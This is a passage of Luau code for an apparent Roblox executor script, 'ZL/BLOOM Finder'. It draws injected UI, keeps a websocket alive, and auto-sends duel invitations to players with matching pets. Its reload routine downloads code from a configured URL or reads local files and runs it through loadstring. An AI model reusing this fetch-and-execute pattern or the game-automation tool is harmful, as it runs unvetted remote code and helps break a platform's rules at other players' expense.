t1.pvPFinderButton.Position = UDim2.new(0.5, -5, 0, 10)
t1.pvPFinderButton.Text = "pf"
t1.pvPFinderButton.TextSize = 14
t1.pvPFinderButton.Font = Enum.Font.GothamBold
t1.pvPFinderButton.TextColor3 = Color3.fromRGB(255, 100, 100)
t1.pvPFinderButton.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
t1.pvPFinderButton.BackgroundTransparency = 0.25
t1.pvPFinderButton.BorderSizePixel = 1
t1.pvPFinderButton.Parent = t1.zlChat
t1.pvPFinderButton.Visible = false
t1.uiCorner = Instance.new("UICorner")
t1.uiCorner.CornerRadius = UDim.new(0, 30)
t1.uiCorner.Parent = t1.pvPFinderButton
t1.tradeFinderButton = Instance.new("TextButton")
t1.tradeFinderButton.Size = UDim2.new(0, 100, 0, 39)
t1.tradeFinderButton.Position = UDim2.new(0.5, 105, 0, 10)
t1.tradeFinderButton.Text = "tf"
t1.tradeFinderButton.TextSize = 14
t1.tradeFinderButton.Font = Enum.Font.GothamBold
t1.tradeFinderButton.TextColor3 = Color3.fromRGB(100, 200, 255)
t1.tradeFinderButton.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
t1.tradeFinderButton.BackgroundTransparency = 0.25
t1.tradeFinderButton.BorderSizePixel = 1
t1.tradeFinderButton.Parent = t1.zlChat
t1.tradeFinderButton.Visible = false
t1.uiCorner2 = Instance.new("UICorner")
t1.uiCorner2.CornerRadius = UDim.new(0, 30)
t1.uiCorner2.Parent = t1.tradeFinderButton
t1.parent16 = Instance.new("Frame")
t1.parent16.Size = UDim2.new(0, 340, 0, 200)
t1.parent16.Position = UDim2.new(0.5, -170, 0, 54)
t1.parent16.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
t1.parent16.BackgroundTransparency = 0.25
t1.parent16.BorderSizePixel = 0
t1.parent16.Visible = false
t1.parent16.Parent = t1.zlChat
t1.parent17 = Instance.new("ScrollingFrame")
t1.parent17.Size = UDim2.new(1, -10, 1, -45)
t1.parent17.Position = UDim2.new(0, 5, 0, 5)
t1.parent17.CanvasSize = UDim2.new(0, 0, 0, 0)
t1.parent17.ScrollBarThickness = 3
t1.parent17.BackgroundTransparency = 1
t1.parent17.BorderSizePixel = 0
t1.parent17.AutomaticCanvasSize = Enum.AutomaticSize.Y
t1.parent17.ScrollingDirection = Enum.ScrollingDirection.Y
t1.parent17.Parent = t1.parent16
t1.uiListLayout = Instance.new("UIListLayout")
t1.uiListLayout.Padding = UDim.new(0, 3)
t1.uiListLayout.HorizontalAlignment = Enum.HorizontalAlignment.Left
t1.uiListLayout.VerticalAlignment = Enum.VerticalAlignment.Bottom
t1.uiListLayout.SortOrder = Enum.SortOrder.LayoutOrder
t1.uiListLayout.Parent = t1.parent17
t1.textBox = Instance.new("TextBox")
t1.textBox.Size = UDim2.new(1, -65, 0, 35)
t1.textBox.Position = UDim2.new(0, 5, 1, -40)
t1.textBox.PlaceholderText = "Message..."
t1.textBox.Text = ""
t1.textBox.TextSize = 12
t1.textBox.TextColor3 = Color3.new(1, 1, 1)
t1.textBox.BackgroundColor3 = Color3.fromRGB(35, 35, 35)
t1.textBox.BorderSizePixel = 0
t1.textBox.ClearTextOnFocus = false
t1.textBox.Parent = t1.parent16
t1.sendButton = Instance.new("TextButton")
t1.sendButton.Size = UDim2.new(0, 55, 0, 35)
t1.sendButton.Position = UDim2.new(1, -60, 1, -40)
t1.sendButton.Text = "Send"
t1.sendButton.TextSize = 12
t1.sendButton.TextColor3 = Color3.new(1, 1, 1)
t1.sendButton.BackgroundColor3 = Color3.fromRGB(45, 45, 45)
t1.sendButton.BorderSizePixel = 0
t1.sendButton.Parent = t1.parent16
showNotification = function(p42, p43, p44)
	local StarterGui = t1.StarterGui
	local v177 = StarterGui
	local SetCore = StarterGui.SetCore

	pcall(function()
		SetCore(v177, "SendNotification", {
			Title = p42,
			Text = p43,
			Duration = p44 or 5
		})
	end)
end

showBloomRequestNotification = function(requestType)
	local gui = t1.zlChat
	if not gui or not gui.Parent then return end
	local isTrade = string.lower(tostring(requestType)) == "trade"
	local message = isTrade and "Solicitud de trade enviada" or "Solicitud de duelo enviada"
	local accent = isTrade and Color3.fromRGB(0, 190, 255) or Color3.fromRGB(0, 235, 255)
	local toast = Instance.new("Frame")
	toast.Name = "BloomRequestToast"
	toast.AnchorPoint = Vector2.new(0.5, 0.5)
	toast.Size = UDim2.fromOffset(238, 42)
	toast.Position = UDim2.new(0.5, 0, 0.78, 18)
	toast.BackgroundColor3 = Color3.fromRGB(7, 12, 20)
	toast.BackgroundTransparency = 0.08
	toast.BorderSizePixel = 0
	toast.ZIndex = 9000
	toast.Parent = gui
	local corner = Instance.new("UICorner")
	corner.CornerRadius = UDim.new(0, 13)
	corner.Parent = toast
	local stroke = Instance.new("UIStroke")
	stroke.Color = accent
	stroke.Thickness = 1.5
	stroke.Transparency = 0.12
	stroke.Parent = toast
	local gradient = Instance.new("UIGradient")
	gradient.Rotation = 0
	gradient.Color = ColorSequence.new({
		ColorSequenceKeypoint.new(0, Color3.fromRGB(8, 24, 40)),
		ColorSequenceKeypoint.new(0.55, Color3.fromRGB(10, 16, 27)),
		ColorSequenceKeypoint.new(1, Color3.fromRGB(5, 9, 16))
	})
	gradient.Parent = toast
	local bar = Instance.new("Frame")
	bar.Size = UDim2.new(0, 3, 1, -14)
	bar.Position = UDim2.fromOffset(7, 7)
	bar.BackgroundColor3 = accent
	bar.BorderSizePixel = 0
	bar.ZIndex = 9001
	bar.Parent = toast
	local barCorner = Instance.new("UICorner")
	barCorner.CornerRadius = UDim.new(1, 0)
	barCorner.Parent = bar
	local label = Instance.new("TextLabel")
	label.BackgroundTransparency = 1
	label.Position = UDim2.fromOffset(17, 0)
	label.Size = UDim2.new(1, -24, 1, 0)
	label.Font = Enum.Font.GothamBold
	label.Text = message
	label.TextColor3 = Color3.fromRGB(245, 250, 255)
	label.TextSize = 11
	label.TextWrapped = true
	label.TextXAlignment = Enum.TextXAlignment.Left
	label.ZIndex = 9002
	label.Parent = toast
	toast.Position = UDim2.new(0.5, 0, 0.78, 30)
	toast.BackgroundTransparency = 1
	label.TextTransparency = 1
	TweenService:Create(toast, TweenInfo.new(0.32, Enum.EasingStyle.Back, Enum.EasingDirection.Out), {
		Position = UDim2.new(0.5, 0, 0.78, 0), BackgroundTransparency = 0.08
	}):Play()
	TweenService:Create(label, TweenInfo.new(0.22), {TextTransparency = 0}):Play()
	task.delay(2.6, function()
		if not toast.Parent then return end
		local out = TweenService:Create(toast, TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.In), {
			Position = UDim2.new(0.5, 0, 0.78, 20), BackgroundTransparency = 1
		})
		TweenService:Create(label, TweenInfo.new(0.18), {TextTransparency = 1}):Play()
		out:Play()
		out.Completed:Wait()
		if toast.Parent then toast:Destroy() end
	end)
end
t1.isInterfacePaused = false
t1.parent18 = Instance.new("TextButton")
t1.parent18.Size = UDim2.new(0, 40, 0, 39)
t1.parent18.Position = UDim2.new(0.5, 215, 0, 10)
t1.parent18.Text = "⏸"
t1.parent18.TextSize = 16
t1.parent18.Font = Enum.Font.GothamBold
t1.parent18.TextColor3 = Color3.fromRGB(0, 220, 255)
t1.parent18.BackgroundColor3 = Color3.fromRGB(20, 20, 20)
t1.parent18.BackgroundTransparency = 0.25
t1.parent18.BorderSizePixel = 1
t1.parent18.Parent = t1.zlChat
t1.parent18.Visible = false
t1.uiCorner3 = Instance.new("UICorner")
t1.uiCorner3.CornerRadius = UDim.new(0, 30)
t1.uiCorner3.Parent = t1.parent18

do
	t1.parent18.MouseButton1Click:Connect(function()
		t1.isInterfacePaused = not t1.isInterfacePaused

		local text = t1.isInterfacePaused and "▶"

		t1.parent18.Text = text or "⏸"
		t1.parent18.TextColor3 = t1.isInterfacePaused and Color3.fromRGB(0, 225, 255) or Color3.fromRGB(0, 220, 255)

		if not t1.isInterfacePaused then
			task.spawn(function()
				if t1.isPvpFinderOpen and updatePlayersListIncremental then
					updatePlayersListIncremental()
				end

				if t1.isTradeFinderOpen and updateTradePlayersListIncremental then
					updateTradePlayersListIncremental()
				end
			end)
		end
	end)
end

t1.unloadZLFinder = function(p45)
	t1._unloading = true
	t1.isReconnecting = false
	t1.reconnectAttempts = 99
	pcall(function()
		if t1.socketConnection then
			if t1.socketConnection.Close then
				t1.socketConnection:Close()
			elseif t1.socketConnection.close then
				t1.socketConnection:close()
			end
		end
	end)
	t1.socketConnection = nil
	t1.isSocketConnected = false
	t1.isSocketAuthenticated = false
	t1.isMatchmakingActive = false
	t1.isMainMenuOpen = false
	t1.isPvpFinderOpen = false
	t1.isTradeFinderOpen = false
	t1.isItemSelectionOpen = false
	t1.isLeaderboardOpen = false
	t1.isPremiumWindowOpen = false

	for _, v in ipairs({
		"parent11",
		"parent12",
		"parent13",
		"parent14",
		"parent15",
		"parent16",
		"parent37"
	}) do
		pcall(function()
			local v182 = t1[v]

			if v182 and v182.Destroy then
				v182:Destroy()
			end

			t1[v] = nil
		end)
	end

	if p45 then
		pcall(function()
			if t1.zlChat then
				t1.zlChat:Destroy()
			end
		end)
		t1.zlChat = nil
		pcall(function()
			if t1.reloadGui then
				t1.reloadGui:Destroy()
			end
		end)
		t1.reloadGui = nil
		pcall(function()
			local CoreGui = game:GetService("CoreGui")

			for _, v in ipairs({
				"ZLChat",
				"ZLFinderReloadBtn"
			}) do
				local v186 = CoreGui:FindFirstChild(v)

				if v186 then
					v186:Destroy()
				end
			end

			local PlayerGui = LocalPlayer and LocalPlayer:FindFirstChild("PlayerGui")

			if PlayerGui then
				for _, v in ipairs({
					"ZLChat",
					"ZLFinderReloadBtn"
				}) do
					local v190 = PlayerGui:FindFirstChild(v)

					if v190 then
						v190:Destroy()
					end
				end
			end
		end)
		pcall(function()
			if getgenv then
				getgenv().__ZL_FINDER_RUNNING = false
			end
		end)
	end
end
t1.reloadZLFinder = function()
	if t1._reloadInProgress then
		return
	end

	t1._reloadInProgress = true
	pcall(function()
		if showNotification then
			showNotification("🔄 Reload", "Refreshing connection & UI...", 2)
		end
	end)
	pcall(function()
		t1.unloadZLFinder(false)
	end)
	task.wait(0.15)
	t1._unloading = false
	t1.isReconnecting = false
	t1.reconnectAttempts = 0
	t1.isMatchmakingActive = false

	local u191 = false

	pcall(function()
		if type(t1.connectSocket) == "function" then
			if t1.connectSocket() ~= false then
				u191 = true
			end
		end
	end)
	pcall(function()
		if type(updateConnectionStatus) == "function" then
			updateConnectionStatus(t1.isSocketConnected and t1.isSocketAuthenticated, nil, false)
		end
	end)
	pcall(function()
		if t1.isPvpFinderOpen and type(updatePlayersListIncremental) == "function" then
			updatePlayersListIncremental()
		end

		if t1.isTradeFinderOpen and type(updateTradePlayersListIncremental) == "function" then
			updateTradePlayersListIncremental()
		end
	end)

	if not u191 then
		pcall(function()
			if getgenv then
				if type(getgenv().__ZL_FINDER_SOURCE) == "string" then
					if #getgenv().__ZL_FINDER_SOURCE > 50 then
						t1.unloadZLFinder(true)
						task.wait(0.2)

						local chunk = loadstring(getgenv().__ZL_FINDER_SOURCE)

						if chunk then
							task.spawn(chunk)
							u191 = true
						end
					end
				end
			end
		end)
	end

	if not u191 then
		pcall(function()
			local __ZL_FINDER_URL = getgenv and getgenv().__ZL_FINDER_URL

			if type(__ZL_FINDER_URL) == "string" and #__ZL_FINDER_URL > 8 then
				local Body

				if request then
					local v195 = request({
						Url = __ZL_FINDER_URL,
						Method = "GET"
					})

					Body = v195 and (v195.Body or v195.body)
				end

				if not Body then
					pcall(function()
						Body = game:HttpGet(__ZL_FINDER_URL)
					end)
				end

				if Body and #Body > 50 then
					t1.unloadZLFinder(true)
					task.wait(0.2)

					local chunk = loadstring(Body)

					if chunk then
						task.spawn(chunk)
						u191 = true
					end
				end
			end
		end)
	end

	if not u191 then
		pcall(function()
			local t10 = {
				getgenv and getgenv().__ZL_FINDER_FILE,
				"Zl finder no cooldown.txt",
				"ZL finder no cooldown.txt",
				"zl_finder.txt",
				"ZLFinder.lua"
			}

			for _, v in ipairs(t10) do
				if type(v) ~= "string" or v == "" then
				else
					local u200 = false

					pcall(function()
						if isfile and isfile(v) then
							u200 = true
						end
					end)

					if u200 then
						local v201 = readfile(v)

						if v201 and #v201 > 50 then
							t1.unloadZLFinder(true)
							task.wait(0.2)

							local chunk = loadstring(v201)

							if chunk then
								task.spawn(chunk)
								u191 = true

								break
							end
						else
						end
					else
					end
				end
			end
		end)
	end

	if u191 then
		pcall(function()
			if showNotification then
				showNotification("✅ Reloaded", "BLOOM FINDER refreshed", 3)
			end
		end)
	else
		pcall(function()
			if showNotification then
				showNotification("⚠️ Partial reload", "UI kept. Socket may still be down — tap Reload again or check connection.", 4, true)
			end
		end)
	end

	t1._reloadInProgress = false
end
t1.spamReloadUntilFixed = false
t1.antiWebSocketEnabled = false
t1._spamReloadToken = 0
t1._antiWsToken = 0
t1._lastWsPingAt = 0

do
	t1.isWsHealthy = function()
		return t1.isSocketConnected == true and t1.isSocketAuthenticated == true and t1.socketConnection ~= nil
	end
end

t1.sendWsKeepAlive = function()
	local socketConnection = t1.socketConnection

	if not socketConnection then
		return false
	end

	local u204 = false

	pcall(function()
		local Send = socketConnection.Send or socketConnection.send

		if Send then
			Send(socketConnection, HttpService:JSONEncode({
				type = "subscribe",
				channels = {
					"duels",
					"trades"
				}
			}))
			u204 = true

			return
		end
	end)
	t1._lastWsPingAt = os.clock()

	return u204
end
t1.startSpamReloadUntilFixed = function()
	if t1.spamReloadUntilFixed then
		return
	end

	t1.spamReloadUntilFixed = true
	t1._spamReloadToken = (t1._spamReloadToken or 0) + 1

	local _spamReloadToken = t1._spamReloadToken

	pcall(function()
		if showNotification then
			showNotification("🔁 Spam Reload", "Reloading until WebSocket is fixed...", 3)
		end
	end)
	task.spawn(function()
		local n3 = 0

		while t1.spamReloadUntilFixed and _spamReloadToken == t1._spamReloadToken and not t1._unloading do
			if t1.isWsHealthy() then
				t1.spamReloadUntilFixed = false
				pcall(function()
					if showNotification then
						showNotification("✅ Fixed", "WebSocket connected & authenticated", 3)
					end
				end)
				pcall(function()
					if t1._refreshMiniMenu then
						t1._refreshMiniMenu()
					end
				end)

				break
			end

			n3 += 1

			local function v208()
				t1._unloading = false
				t1.isReconnecting = false

				if (t1.reconnectAttempts or 0) >= 3 then
					t1.reconnectAttempts = 0
				end

				if type(t1.reloadZLFinder) == "function" then
					t1.reloadZLFinder()
				elseif type(t1.connectSocket) == "function" then
					t1.connectSocket()
				end
			end

			pcall(v208)

			local v209 = math.clamp(0.8 + n3 * 0.15, 0.8, 3.5)

			task.wait(v209)
		end

		t1.spamReloadUntilFixed = false
		pcall(function()
			if t1._refreshMiniMenu then
				t1._refreshMiniMenu()
			end
		end)
	end)
end
t1.stopSpamReloadUntilFixed = function()
	t1.spamReloadUntilFixed = false
	t1._spamReloadToken = (t1._spamReloadToken or 0) + 1

	local function v210()
		if showNotification then
			showNotification("⏹ Spam Reload", "Stopped", 2)
		end
	end

	pcall(v210)
	pcall(function()
		if t1._refreshMiniMenu then
			t1._refreshMiniMenu()
		end
	end)
end
t1._autoSend = {
	active = false,
	mode = nil,
	includeMutatedGarama = true,
	includeColoredGarama = true,
	token = 0,
	sent = {},
	offGui = nil,
	cooldown = 2.2
}
t1._autoSendNameHas = function(p46, p47)
	local v211 = string.lower(tostring(p46.animal or ""))
	local v212 = string.lower(tostring(p46.animalDisplayName or ""))

	for _, v in ipairs(p47) do
		local v215 = string.lower(v)

		if string.find(v211, v215, 1, true) or string.find(v212, v215, 1, true) then
			return true
		end
	end

	return false
end
t1._autoSendIsDragon = function(p48)
	return t1._autoSendNameHas(p48, {
		"dragon cannelloni",
		"dragoncannelloni",
		"cannelloni"
	})
end
t1._autoSendIsGarama = function(p49)
	if not t1._autoSendNameHas(p49, { "garama" }) then
		return false
	end

	local v216 = string.lower(tostring(p49.mutation or "none"))

	if v216 ~= "none" then
		if v216 ~= "" then
			if not t1._autoSend.includeMutatedGarama then
				return false
			end

			if ({
				rainbow = true,
				gold = true,
				golden = true,
				diamond = true,
				galaxy = true,
				lava = true,
				crystal = true,
				radioactive = true,
				cursed = true,
				cyber = true,
				divine = true,
				yinyang = true,
				["yin yang"] = true,
				blood = true,
				neon = true,
				emerald = true,
				ruby = true,
				sapphire = true,
				purple = true,
				blue = true,
				red = true,
				green = true,
				pink = true,
				orange = true
			})[v216] then
				return t1._autoSend.includeColoredGarama ~= false
			end

			return true
		end
	end

	return true
end
t1._autoSendIsPractice = function(p50)
	local genValue = p50.genValue

	if genValue == nil and p50.genText then
		genValue = t1.parseGenerationAmount(p50.genText)
	end

	local v218 = tonumber(genValue) or 0

	return v218 >= 1 and v218 <= 250
end
t1._showAutoSendOffButton = function()
	pcall(function()
		if t1._autoSend.offGui then
			t1._autoSend.offGui:Destroy()
		end
	end)

	local ScreenGui = Instance.new("ScreenGui")

	ScreenGui.Name = "FUA8AutoSendOff"
	ScreenGui.ResetOnSpawn = false
	ScreenGui.IgnoreGuiInset = true
	ScreenGui.DisplayOrder = 101
	pcall(function()
		ScreenGui.Parent = game:GetService("CoreGui")
	end)

	if not ScreenGui.Parent and LocalPlayer then
		pcall(function()
			ScreenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
		end)
	end

	t1._autoSend.offGui = ScreenGui

	local TextButton = Instance.new("TextButton")

	TextButton.Name = "OffBtn"
	TextButton.AnchorPoint = Vector2.new(0.5, 0)
	TextButton.Size = UDim2.new(0, 150, 0, 34)
	TextButton.Position = UDim2.new(0.5, 0, 0, 54)
	TextButton.BackgroundColor3 = Color3.fromRGB(130, 50, 180)
	TextButton.Text = "STOP AUTO SEND"
	TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
	TextButton.Font = Enum.Font.GothamBlack
	TextButton.TextSize = 13
	TextButton.ZIndex = 10000
	TextButton.Parent = ScreenGui

	local UICorner = Instance.new("UICorner")

	UICorner.CornerRadius = UDim.new(0, 10)
	UICorner.Parent = TextButton

	local UIStroke = Instance.new("UIStroke")

	UIStroke.Color = Color3.fromRGB(220, 180, 255)
	UIStroke.Thickness = 1.2
	UIStroke.Transparency = 0.3
	UIStroke.Parent = TextButton
	TextButton.MouseButton1Click:Connect(function()
		t1.stopAutoSend()
	end)
end
t1.stopAutoSend = function(p51)
	if not t1._autoSend then
		t1._autoSend = {
			active = false,
			token = 0,
			sent = {},
			cooldown = 2.2
		}
	end

	local active = t1._autoSend.active

	t1._autoSend.active = false
	t1._autoSend.token = (t1._autoSend.token or 0) + 1
	pcall(function()
		if t1._autoSend.offGui then
			t1._autoSend.offGui:Destroy()
		end
	end)
	t1._autoSend.offGui = nil

	if active and not p51 and showNotification then
		showNotification("Auto Send", "Stopped", 2)
	end
end

do
	t1.startAutoSend = function(p52)
		if not t1.requireFascesAccess() then
			return
		end

		if p52 ~= "dragon" and p52 ~= "garama" and p52 ~= "practice" then
			return
		end

		if not t1._autoSend then
			t1._autoSend = {
				active = false,
				mode = nil,
				includeMutatedGarama = true,
				includeColoredGarama = true,
				token = 0,
				sent = {},
				offGui = nil,
				cooldown = 2.2
			}
		end

		t1.stopAutoSend(true)
		t1._autoSend.active = true
		t1._autoSend.mode = p52
		t1._autoSend.token = (t1._autoSend.token or 0) + 1

		local token = t1._autoSend.token

		t1._autoSend.sent = t1._autoSend.sent or {}
		t1._showAutoSendOffButton()

		local v225 = p52 == "dragon" and "Dragon Cannelloni" or p52 == "garama" and "Garama" or "Practice ($1–250/s)"

		if showNotification then
			showNotification("Auto Send ON", v225, 3)
		end

		task.spawn(function()
			while t1._autoSend.active and token == t1._autoSend.token do
				if not t1.hasFascesAccess() then
					t1.stopAutoSend(true)

					break
				end

				local pvpListings = t1.pvpListings or {}

				for _, pvpListing in ipairs(pvpListings) do
					if not t1._autoSend.active or token ~= t1._autoSend.token then
						break
					end

					if pvpListing and pvpListing.username then
						if string.lower(tostring(pvpListing.username)) ~= string.lower(LocalPlayer.Name) and (not t1.isPlayerBlocked or not t1.isPlayerBlocked(pvpListing.username)) then
							local v229 = false

							if p52 == "dragon" then
								v229 = t1._autoSendIsDragon(pvpListing)
							elseif p52 == "garama" then
								v229 = t1._autoSendIsGarama(pvpListing)
							elseif p52 == "practice" then
								v229 = t1._autoSendIsPractice(pvpListing)
							end

							if v229 then
								local v230 = tonumber(pvpListing.userId)
								local v231 = v230 and "id:" .. tostring(v230) or "name:" .. string.lower(pvpListing.username)
								local v232 = t1._autoSend.sent[v231] or 0

								if not (tick() - v232 < 45) then
									t1._autoSend.sent[v231] = tick()
									pcall(function()
										if type(t1.sendDuelInvitationOptimized) == "function" then
											t1.sendDuelInvitationOptimized(v230, pvpListing.username)
										end
									end)
									task.wait(t1._autoSend.cooldown or 2.2)
								end
							end
						end
					end
				end

				task.wait(1.5)
			end
		end)
	end
end

do
	t1.openAutoSendGui = function()
		if not t1.requireFascesAccess() then
			return
		end

		pcall(function()
			for _, v in ipairs({
				"FUA8AutoSendPick",
				"FUA8PostSpamPick"
			}) do
				local v235 = game:GetService("CoreGui"):FindFirstChild(v)

				if v235 then
					v235:Destroy()
				end

				if t1.zlChat then
					local v236 = t1.zlChat:FindFirstChild(v)

					if v236 then
						v236:Destroy()
					end
				end
			end
		end)

		local ScreenGui = Instance.new("ScreenGui")

		ScreenGui.Name = "FUA8AutoSendPick"
		ScreenGui.ResetOnSpawn = false
		ScreenGui.IgnoreGuiInset = true
		ScreenGui.DisplayOrder = 100

		local Frame, TextButton

		if t1.zlChat then
			ScreenGui.Parent = t1.zlChat

			local Frame2 = Instance.new("Frame")

			Frame2.Size = UDim2.new(1, 0, 1, 0)
			Frame2.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
			Frame2.BackgroundTransparency = 0.45
			Frame2.BorderSizePixel = 0
			Frame2.Parent = ScreenGui
			Frame = Instance.new("Frame")
			Frame.AnchorPoint = Vector2.new(0.5, 0.5)
			Frame.Size = UDim2.new(0, 320, 0, 360)
			Frame.Position = UDim2.new(0.5, 0, 0.5, 0)
			Frame.BackgroundColor3 = Color3.fromRGB(32, 24, 42)
			Frame.BorderSizePixel = 0
			Frame.Parent = ScreenGui

			local UICorner = Instance.new("UICorner")

			UICorner.CornerRadius = UDim.new(0, 14)
			UICorner.Parent = Frame

			local UIStroke = Instance.new("UIStroke")

			UIStroke.Color = Color3.fromRGB(0, 210, 255)
			UIStroke.Thickness = 1.8
			UIStroke.Transparency = 0.2
			UIStroke.Parent = Frame

			local Frame3 = Instance.new("Frame")

			Frame3.Size = UDim2.new(1, 0, 0, 4)
			Frame3.BackgroundColor3 = Color3.fromRGB(0, 210, 255)
			Frame3.BorderSizePixel = 0
			Frame3.Parent = Frame

			local TextLabel = Instance.new("TextLabel")

			TextLabel.Size = UDim2.new(1, -48, 0, 28)
			TextLabel.Position = UDim2.new(0, 14, 0, 14)
			TextLabel.BackgroundTransparency = 1
			TextLabel.Text = "🎯 Auto Send Duels"
			TextLabel.TextColor3 = Color3.fromRGB(230, 200, 255)
			TextLabel.Font = Enum.Font.GothamBlack
			TextLabel.TextSize = 16
			TextLabel.TextXAlignment = Enum.TextXAlignment.Left
			TextLabel.Parent = Frame
			TextButton = Instance.new("TextButton")
			TextButton.Size = UDim2.new(0, 28, 0, 28)
			TextButton.Position = UDim2.new(1, -38, 0, 12)
			TextButton.BackgroundColor3 = Color3.fromRGB(140, 40, 50)
			TextButton.Text = "X"
			TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
			TextButton.Font = Enum.Font.GothamBold
		else
			pcall(function()
				ScreenGui.Parent = game:GetService("CoreGui")
			end)

			if not ScreenGui.Parent and LocalPlayer then
				pcall(function()
					ScreenGui.Parent = LocalPlayer:WaitForChild("PlayerGui")
				end)
			end

			local Frame2 = Instance.new("Frame")

			Frame2.Size = UDim2.new(1, 0, 1, 0)
			Frame2.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
			Frame2.BackgroundTransparency = 0.45
			Frame2.BorderSizePixel = 0
			Frame2.Parent = ScreenGui
			Frame = Instance.new("Frame")
			Frame.AnchorPoint = Vector2.new(0.5, 0.5)
			Frame.Size = UDim2.new(0, 320, 0, 360)
			Frame.Position = UDim2.new(0.5, 0, 0.5, 0)
			Frame.BackgroundColor3 = Color3.fromRGB(32, 24, 42)
			Frame.BorderSizePixel = 0
			Frame.Parent = ScreenGui

			local UICorner = Instance.new("UICorner")

			UICorner.CornerRadius = UDim.new(0, 14)
			UICorner.Parent = Frame

			local UIStroke = Instance.new("UIStroke")

			UIStroke.Color = Color3.fromRGB(0, 210, 255)
			UIStroke.Thickness = 1.8
			UIStroke.Transparency = 0.2
			UIStroke.Parent = Frame

			local Frame3 = Instance.new("Frame")

			Frame3.Size = UDim2.new(1, 0, 0, 4)
			Frame3.BackgroundColor3 = Color3.fromRGB(0, 210, 255)
			Frame3.BorderSizePixel = 0
			Frame3.Parent = Frame

			local TextLabel = Instance.new("TextLabel")

			TextLabel.Size = UDim2.new(1, -48, 0, 28)
			TextLabel.Position = UDim2.new(0, 14, 0, 14)
			TextLabel.BackgroundTransparency = 1
			TextLabel.Text = "🎯 Auto Send Duels"
			TextLabel.TextColor3 = Color3.fromRGB(230, 200, 255)
			TextLabel.Font = Enum.Font.GothamBlack
			TextLabel.TextSize = 16
			TextLabel.TextXAlignment = Enum.TextXAlignment.Left
			TextLabel.Parent = Frame
			TextButton = Instance.new("TextButton")
			TextButton.Size = UDim2.new(0, 28, 0, 28)
			TextButton.Position = UDim2.new(1, -38, 0, 12)
			TextButton.BackgroundColor3 = Color3.fromRGB(140, 40, 50)
			TextButton.Text = "X"
			TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
			TextButton.Font = Enum.Font.GothamBold
		end

		TextButton.TextSize = 13
		TextButton.Parent = Frame

		local UICorner = Instance.new("UICorner")

		UICorner.CornerRadius = UDim.new(0, 8)
		UICorner.Parent = TextButton
		TextButton.MouseButton1Click:Connect(function()
			ScreenGui:Destroy()
		end)

		local TextLabel = Instance.new("TextLabel")

		TextLabel.Size = UDim2.new(1, -28, 0, 18)
		TextLabel.Position = UDim2.new(0, 14, 0, 44)
		TextLabel.BackgroundTransparency = 1
		TextLabel.Text = "Auto-duel matching listings (duels only)"
		TextLabel.TextColor3 = Color3.fromRGB(180, 160, 210)
		TextLabel.Font = Enum.Font.Gotham
		TextLabel.TextSize = 12
		TextLabel.TextXAlignment = Enum.TextXAlignment.Left
		TextLabel.Parent = Frame

		local function createTextButton(p53, p54, p55, p56)
			local TextButton2 = Instance.new("TextButton")

			TextButton2.Size = UDim2.new(1, -28, 0, 42)
			TextButton2.Position = UDim2.new(0, 14, 0, p54)
			TextButton2.BackgroundColor3 = p55
			TextButton2.Text = p53
			TextButton2.TextColor3 = Color3.fromRGB(255, 255, 255)
			TextButton2.Font = Enum.Font.GothamBold
			TextButton2.TextSize = 14
			TextButton2.Parent = Frame

			local UICorner2 = Instance.new("UICorner")

			UICorner2.CornerRadius = UDim.new(0, 10)
			UICorner2.Parent = TextButton2
			TextButton2.MouseButton1Click:Connect(function()
				ScreenGui:Destroy()
				t1.startAutoSend(p56)
			end)

			return TextButton2
		end

		createTextButton("🐉  Dragon Cannelloni", 72, Color3.fromRGB(160, 50, 60), "dragon")
		createTextButton("🟣  Garama (base + options)", 122, Color3.fromRGB(110, 60, 170), "garama")
		createTextButton("🎯  Practice Duel  ($1–250/s)", 172, Color3.fromRGB(40, 110, 90), "practice")

		local TextLabel2 = Instance.new("TextLabel")

		TextLabel2.Size = UDim2.new(1, -28, 0, 18)
		TextLabel2.Position = UDim2.new(0, 14, 0, 226)
		TextLabel2.BackgroundTransparency = 1
		TextLabel2.Text = "Garama options"
		TextLabel2.TextColor3 = Color3.fromRGB(200, 180, 230)
		TextLabel2.Font = Enum.Font.GothamBold
		TextLabel2.TextSize = 12
		TextLabel2.TextXAlignment = Enum.TextXAlignment.Left
		TextLabel2.Parent = Frame

		local function v256(p57, p58, p59, p60)
			local TextButton2 = Instance.new("TextButton")

			TextButton2.Size = UDim2.new(1, -28, 0, 32)
			TextButton2.Position = UDim2.new(0, 14, 0, p58)
			TextButton2.BackgroundColor3 = Color3.fromRGB(45, 36, 58)
			TextButton2.Text = ""
			TextButton2.Parent = Frame

			local UICorner2 = Instance.new("UICorner")

			UICorner2.CornerRadius = UDim.new(0, 8)
			UICorner2.Parent = TextButton2

			local TextLabel3 = Instance.new("TextLabel")

			TextLabel3.Size = UDim2.new(1, -16, 1, 0)
			TextLabel3.Position = UDim2.new(0, 10, 0, 0)
			TextLabel3.BackgroundTransparency = 1
			TextLabel3.Font = Enum.Font.Gotham
			TextLabel3.TextSize = 13
			TextLabel3.TextXAlignment = Enum.TextXAlignment.Left
			TextLabel3.TextColor3 = Color3.fromRGB(255, 255, 255)
			TextLabel3.Parent = TextButton2

			local function v260()
				local v261 = p59() and "✅  "

				TextLabel3.Text = (v261 or "⬜  ") .. p57
			end

			v260()
			TextButton2.MouseButton1Click:Connect(function()
				p60(not p59())
				v260()
			end)
		end

		v256("Include mutated Garama", 248, function()
			return t1._autoSend.includeMutatedGarama ~= false
		end, function(p61)
			t1._autoSend.includeMutatedGarama = p61
		end)
		v256("Include colored Garama", 286, function()
			return t1._autoSend.includeColoredGarama ~= false
		end, function(p62)
			t1._autoSend.includeColoredGarama = p62
		end)

		if t1._autoSend.active then
			local TextButton2 = Instance.new("TextButton")

			TextButton2.Size = UDim2.new(1, -28, 0, 32)
			TextButton2.Position = UDim2.new(0, 14, 1, -44)
			TextButton2.BackgroundColor3 = Color3.fromRGB(160, 40, 50)
			TextButton2.Text = "STOP AUTO SEND"
			TextButton2.TextColor3 = Color3.fromRGB(255, 255, 255)
